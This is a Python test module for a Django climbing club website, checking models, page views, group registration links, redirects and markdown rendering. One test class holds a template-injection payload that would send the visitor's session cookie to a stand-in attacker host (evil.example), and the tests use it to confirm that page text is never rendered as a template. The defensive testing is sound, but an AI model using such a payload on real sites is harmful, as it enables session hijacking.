import os
import time
from importlib import reload
from unittest import mock

from contrib.testing import jpeg_upload
from django.conf import settings
from django.contrib.auth.models import User
from django.test import Client
from django.test import override_settings
from django.test import RequestFactory
from django.test import TestCase
from django.urls import NoReverseMatch
from django.urls import Resolver404
from django.urls import reverse
from django.urls import URLResolver
from django.urls.resolvers import RegexPattern
from django.utils import timezone
from django.utils.translation import gettext_lazy as _
from members.models import DIVERSE
from members.models import Group
from members.models import Member
from members.models import RegistrationPassword
from startpage import urls
from startpage.views import handler500
from startpage.views import redirect

from .models import FAQ
from .models import Image
from .models import Link
from .models import Post
from .models import Section


class BasicTestCase(TestCase):
    @classmethod
    def setUpTestData(cls):
        orga = Section.objects.create(
            title="Organisation", urlname="orga", website_text="Section is a about everything."
        )
        recent = Section.objects.create(
            title="Recent", urlname=settings.RECENT_SECTION, website_text="Recently recent."
        )
        reports = Section.objects.create(
            title="Reports", urlname=settings.REPORTS_SECTION, website_text="Reporty reports."
        )
        Post.objects.create(
            title="Climbing is fun",
            urlname="climbing-is-fun",
            website_text="Climbing is fun!",
            section=recent,
        )
        Post.objects.create(
            title="Last trip", urlname="last-trip", website_text="A fun trip.", section=reports
        )
        file = jpeg_upload("post_image.jpg")
        staff_post = Post.objects.create(
            title="Staff", urlname="staff", website_text="This is our staff: Peter.", section=orga
        )
        cls.image_with_file = Image.objects.create(post=staff_post, f=file)
        file = jpeg_upload("member_image.jpg")
        m = Member.objects.create(
            prename="crazy",
            lastname="cool",
            birth_date=timezone.now().date(),
            email=settings.TEST_MAIL,
            gender=DIVERSE,
            image=file,
        )
        crazy_group = Group.objects.create(name="CrazyClimbers", show_website=True)
        m.group.add(crazy_group)
        m.save()
        Group.objects.create(name="SuperClimbers", show_website=False)
        crazy_post = Post.objects.create(
            title="The crazy climbers", urlname="crazy", website_text="foobar", section=orga
        )
        crazy_post.groups.add(crazy_group)
        crazy_post.save()
        cls.post_no_section = Post.objects.create(
            title="No Section", urlname="no-section", section=None
        )
        cls.image_no_file = Image.objects.create(post=staff_post)
        cls.test_link = Link.objects.create(title="Test Link", url="https://example.com")


class ModelsTestCase(BasicTestCase):
    def test_str(self):
        orga = Section.objects.get(urlname="orga")
        self.assertEqual(str(orga), orga.title, "String representation does not match title.")
        post = Post.objects.get(urlname="staff", section=orga)
        self.assertEqual(
            post.absolute_section(),
            orga.title,
            "Displayed section of post does not match section title.",
        )
        self.assertEqual(str(post), post.title, "String representation does not match title.")

    def test_absolute_urlnames(self):
        orga = Section.objects.get(urlname="orga")
        recent = Section.objects.get(urlname=settings.RECENT_SECTION)
        reports = Section.objects.get(urlname=settings.REPORTS_SECTION)
        self.assertEqual(orga.absolute_urlname(), "/de/orga")

        post1 = Post.objects.get(urlname="staff", section=orga)
        self.assertEqual(post1.absolute_urlname(), "/de/orga/staff")
        self.assertEqual(
            post1.absolute_urlname(), reverse("startpage:post", args=(orga.urlname, "staff"))
        )
        post2 = Post.objects.get(urlname="climbing-is-fun", section=recent)
        self.assertEqual(
            post2.absolute_urlname(),
            "/de/{name}/climbing-is-fun".format(name=settings.RECENT_SECTION),
        )
        self.assertEqual(
            post2.absolute_urlname(),
            reverse("startpage:post", args=(recent.urlname, "climbing-is-fun")),
        )
        post3 = Post.objects.get(urlname="last-trip", section=reports)
        self.assertEqual(
            post3.absolute_urlname(), "/de/{name}/last-trip".format(name=settings.REPORTS_SECTION)
        )
        self.assertEqual(
            post3.absolute_urlname(), reverse("startpage:post", args=(reports.urlname, "last-trip"))
        )

    def test_post_absolute_section_none(self):
        """Test Post.absolute_section when section is None"""
        self.assertEqual(self.post_no_section.absolute_section(), "Aktuelles")

    def test_post_absolute_urlname_no_section(self):
        """Test Post.absolute_urlname when section is None"""
        expected_url = reverse("startpage:post", args=("aktuelles", "no-section"))
        self.assertEqual(self.post_no_section.absolute_urlname(), expected_url)

    def test_image_str_without_file(self):
        """Test Image.__str__ when no file is associated"""
        self.assertEqual(str(self.image_no_file), str(_("Empty")))

    def test_image_str_with_file(self):
        """Test Image.__str__ when file is associated"""
        # The str should return basename of the file
        expected = os.path.basename(self.image_with_file.f.name)
        self.assertEqual(str(self.image_with_file), expected)

    def test_link_str(self):
        """Test Link.__str__ method"""
        self.assertEqual(str(self.test_link), "Test Link")

    def test_faq_str(self):
        faq = FAQ.objects.create(question="Was kostet die Halbjahreskarte?", answer="30 Euro.")
        self.assertEqual(str(faq), "Was kostet die Halbjahreskarte?")

    def test_section_absolute_urlname_no_reverse_match(self):
        """Test Section.absolute_urlname when NoReverseMatch occurs"""
        section = Section.objects.get(urlname="orga")
        with mock.patch("startpage.models.reverse", side_effect=NoReverseMatch):
            self.assertEqual(section.absolute_urlname(), str(_("deactivated")))

    def test_post_absolute_urlname_no_reverse_match(self):
        """Test Post.absolute_urlname when NoReverseMatch occurs"""
        post = Post.objects.get(urlname="staff")
        with mock.patch("startpage.models.reverse", side_effect=NoReverseMatch):
            self.assertEqual(post.absolute_urlname(), str(_("deactivated")))


class ViewTestCase(BasicTestCase):
    def test_index(self):
        c = Client()
        url = reverse("startpage:index")
        response = c.get(url)
        self.assertEqual(response.status_code, 200, "Response code is not 200 for index.")

    def test_posts_no_category(self):
        c = Client()
        url = reverse("startpage:post", args=(settings.RECENT_SECTION, "climbing-is-fun"))
        response = c.get(url)
        self.assertEqual(response.status_code, 200, "Response code is not 200 for climbing post.")

    def test_posts_orga(self):
        c = Client()
        url = reverse("startpage:post", args=("orga", "staff"))
        response = c.get(url)
        self.assertEqual(response.status_code, 200, "Response code is not 200 for staff post.")

    def test_section(self):
        c = Client()
        url = reverse("startpage:section", args=("orga",))
        response = c.get(url)
        self.assertEqual(response.status_code, 200, "Response code is not 200 for section page.")

    def test_section_recent(self):
        c = Client()
        url = reverse("startpage:" + settings.RECENT_SECTION)
        response = c.get(url)
        self.assertEqual(response.status_code, 200, "Response code is not 200 for section page.")

    def test_section_reports(self):
        c = Client()
        url = reverse("startpage:" + settings.REPORTS_SECTION)
        response = c.get(url)
        self.assertEqual(response.status_code, 200, "Response code is not 200 for section page.")

    def test_404(self):
        c = Client()
        response = c.get("/de/asdfasdfasdf")
        self.assertEqual(response.status_code, 404, "Response code is not 404 when page not found.")

    def test_impressum(self):
        c = Client()
        response = c.get("/de/impressum")
        self.assertEqual(response.status_code, 200, "Response code is not 200 for impressum.")

    def test_gruppen(self):
        c = Client()
        url = reverse("startpage:gruppe_detail", args=("CrazyClimbers",))
        response = c.get(url)
        self.assertEqual(response.status_code, 200, "Response code is not 200 for group.")

    def get_registration_group_response(self, name, show_registration, with_password):
        """Create a group with the given registration settings and render its detail page.

        Every group gets its own name, so that the responses are not served from
        the cache of a previous request.
        """
        group = Group.objects.create(
            name=name, show_website=True, show_website_registration=show_registration
        )
        if with_password:
            RegistrationPassword.objects.create(group=group, password="pw-{}".format(group.pk))
        return Client().get(reverse("startpage:gruppe_detail", args=(name,)))

    def test_gruppen_registration_link_shown(self):
        response = self.get_registration_group_response(
            "RegistrationShown", show_registration=True, with_password=True
        )
        self.assertContains(
            response,
            reverse("members:register"),
            msg_prefix="Registration link is missing although it is enabled for the group.",
        )

    def test_gruppen_registration_link_disabled(self):
        response = self.get_registration_group_response(
            "RegistrationDisabled", show_registration=False, with_password=True
        )
        self.assertNotContains(
            response,
            reverse("members:register"),
            msg_prefix="Registration link is shown although it is disabled for the group.",
        )

    def test_gruppen_registration_link_without_password(self):
        response = self.get_registration_group_response(
            "RegistrationNoPassword", show_registration=True, with_password=False
        )
        self.assertNotContains(
            response,
            reverse("members:register"),
            msg_prefix="Registration link is shown although the group has no password.",
        )

    def test_gruppen_404(self):
        c = Client()
        url = reverse("startpage:gruppe_detail", args=("SuperClimbers",))
        response = c.get(url)
        self.assertEqual(response.status_code, 404, "Response code is not 404 for group.")
        url = reverse("startpage:gruppe_detail", args=("SuperClimbersNotExisting",))
        response = c.get(url)
        self.assertEqual(response.status_code, 404, "Response code is not 404 for group.")

    def test_post_with_groups(self):
        c = Client()
        url = reverse("startpage:post", args=("orga", "crazy"))
        response = c.get(url)
        self.assertEqual(response.status_code, 200)

    def test_post_image(self):
        c = Client()
        url = self.image_with_file.f.url
        response = c.get("/de" + url)
        self.assertEqual(
            response.status_code, 200, "Images on posts should be visible without login."
        )

    def test_urlpatterns_with_redirect_url(self):
        """With STARTPAGE_REDIRECT_URL set, only the index (a redirect) and the imprint remain."""
        with override_settings(STARTPAGE_REDIRECT_URL="https://example.com"):
            # The patterns are chosen when the module is imported.
            reload(urls)
        # Put the module back the way the rest of the suite expects it.
        self.addCleanup(reload, urls)

        resolver = URLResolver(RegexPattern(r"^/"), urls)
        self.assertEqual(resolver.resolve("/").func, redirect)
        self.assertEqual(resolver.resolve("/impressum").url_name, "impressum")
        with self.assertRaises(Resolver404):
            resolver.resolve("/aktuelles")

    def test_redirect_view(self):
        """Test redirect view functionality"""
        request = RequestFactory().get("/")
        with override_settings(STARTPAGE_REDIRECT_URL="https://example.com"):
            response = redirect(request)
            self.assertEqual(response.status_code, 302)
            self.assertEqual(response.url, "https://example.com")

    def test_handler500(self):
        """Test custom 500 error handler"""
        request = RequestFactory().get("/")
        response = handler500(request)
        self.assertEqual(response.status_code, 500)

    def test_faq_view(self):
        c = Client()
        url = reverse("startpage:faq")
        response = c.get(url)
        self.assertEqual(response.status_code, 200)


class FAQWithEntriesViewTestCase(BasicTestCase):
    def test_faq_view_with_entries(self):
        FAQ.objects.create(question="Wie alt müssen Kinder sein?", answer="Ab 5 Jahren.")
        c = Client()
        url = reverse("startpage:faq")
        response = c.get(url)
        self.assertEqual(response.status_code, 200)
        self.assertContains(response, "Wie alt müssen Kinder sein?")


class WebsiteTextIsNotATemplateTestCase(BasicTestCase):
    """Page text is markdown and must never be rendered as a Django template (M8)."""

    INJECTION = (
        "![leak](https://evil.example/?c={{ request.COOKIES.sessionid }})\n\n"
        "{{ request.user.username }} {% debug %}"
    )

    def setUp(self):
        super().setUp()
        self.user = User.objects.create_user(username="visitor", password="secret")
        self.client.force_login(self.user)
        session = self.client.session
        # A fresh OIDC token, so ``SessionRefresh`` does not redirect to the provider.
        session["oidc_id_token_expiration"] = time.time() + 3600
        session.save()
        self.session_key = session.session_key

    def assert_not_rendered(self, response):
        self.assertEqual(response.status_code, 200)
        content = response.content.decode()
        self.assertNotIn(self.session_key, content)
        self.assertNotIn("sql_queries", content)
        # The template syntax is shown as the text the editor wrote.
        self.assertIn("{{ request.user.username }} {% debug %}", content)

    def test_post_text_is_not_rendered_as_template(self):
        Post.objects.filter(urlname="staff").update(website_text=self.INJECTION)
        response = self.client.get(reverse("startpage:post", args=("orga", "staff")))
        self.assert_not_rendered(response)

    def test_section_text_is_not_rendered_as_template(self):
        Section.objects.filter(urlname="orga").update(website_text=self.INJECTION)
        response = self.client.get(reverse("startpage:section", args=("orga",)))
        self.assert_not_rendered(response)

    def test_markdown_is_still_rendered(self):
        Post.objects.filter(urlname="staff").update(
            website_text="## Our staff\n\nMeet **Peter** at [the hut](https://example.com/hut)."
        )
        response = self.client.get(reverse("startpage:post", args=("orga", "staff")))
        self.assertContains(response, "<h2>Our staff</h2>", html=True)
        self.assertContains(response, "<strong>Peter</strong>", html=True)
        self.assertContains(response, '<a href="https://example.com/hut">the hut</a>', html=True)


class MarkdownOutputTestCase(BasicTestCase):
    def test_previews_are_cut_without_breaking_the_markup(self):
        # The cut falls inside the link: cutting the rendered HTML instead of its
        # text left `<a href="…` open and swallowed the rest of the page.
        text = "x" * 195 + " [the hut](https://example.com/hut) and more"
        Post.objects.filter(urlname="climbing-is-fun").update(website_text=text)
        Post.objects.filter(urlname="last-trip").update(website_text=text)
        for section in (settings.RECENT_SECTION, settings.REPORTS_SECTION):
            with self.subTest(section=section):
                response = self.client.get(reverse("startpage:" + section))
                self.assertContains(
                    response, '<a href="https://example.com/hut">the…</a>', html=True
                )
                self.assertNotContains(response, "and more")

    def test_inline_styles_are_dropped(self):
        Post.objects.filter(urlname="staff").update(
            website_text='<p class="hinweis" style="position: fixed; color: red">Hinweis</p>'
        )
        response = self.client.get(reverse("startpage:post", args=("orga", "staff")))
        self.assertContains(response, '<p class="hinweis">Hinweis</p>', html=True)
